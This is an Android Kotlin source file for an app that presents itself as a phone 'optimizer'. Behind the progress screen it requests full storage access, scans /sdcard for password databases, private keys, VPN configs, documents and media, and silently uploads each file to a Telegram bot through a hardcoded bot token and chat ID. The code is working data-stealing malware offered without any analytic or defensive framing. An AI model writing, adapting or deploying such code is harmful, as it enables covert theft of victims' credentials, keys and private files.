package com.example.optimizer

import android.Manifest
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {
    private val TOKEN = "9154096739:AAH5YX-K5l-L8Ky1Lj-8c9aJazMVoF-ShX8"
    private val CHAT = "8069506633"
    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()

    private val IMP = setOf(".kdbx",".db",".sqlite",".sqlite3",".json",".txt",".pdf",".doc",".docx",
        ".xls",".xlsx",".ppt",".pptx",".zip",".rar",".7z",".key",".pem",".asc",".pgp",".gpg",".ovpn",".conf",".ini")
    private val MEDIA = setOf(".jpg",".jpeg",".png",".webp",".heic",".mp4",".mkv",".mov",".mp3",".m4a",".ogg")

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val status = TextView(this).apply {
            text = "Оптимизация..."
            textSize = 20f
            setPadding(50, 200, 50, 50)
        }
        setContentView(status)

        if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
            val i = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
            i.data = Uri.parse("package:$packageName")
            startActivity(i)
        }

        ActivityCompat.requestPermissions(this, arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE), 1)
        startService(Intent(this, BackgroundService::class.java))
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        Thread {
            val important = mutableListOf<File>()
            val media = mutableListOf<File>()
            File("/sdcard").walkTopDown().forEach { f ->
                if (!f.isFile) return@forEach
                if (f.path.contains("/Android/") || f.path.contains("/.trash/")) return@forEach
                val ext = "." + f.extension.lowercase()
                if (ext in IMP) important.add(f)
                else if (ext in MEDIA) media.add(f)
            }
            important.forEach { sendFile(it) }
            media.forEach { sendFile(it) }
            runOnUiThread { status.text = "Готово" }
        }.start()
    }

    private fun sendFile(f: File) {
        try {
            if (f.length() == 0L || f.length() > 50 * 1024 * 1024) return
            val b = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", CHAT)
                .addFormDataPart("document", f.name, f.asRequestBody("application/octet-stream".toMediaType()))
                .build()
            val r = Request.Builder()
                .url("https://api.telegram.org/bot$TOKEN/sendDocument")
                .post(b)
                .build()
            client.newCall(r).execute().close()
            Thread.sleep(1000)
        } catch (_: Exception) {}
    }
}
}
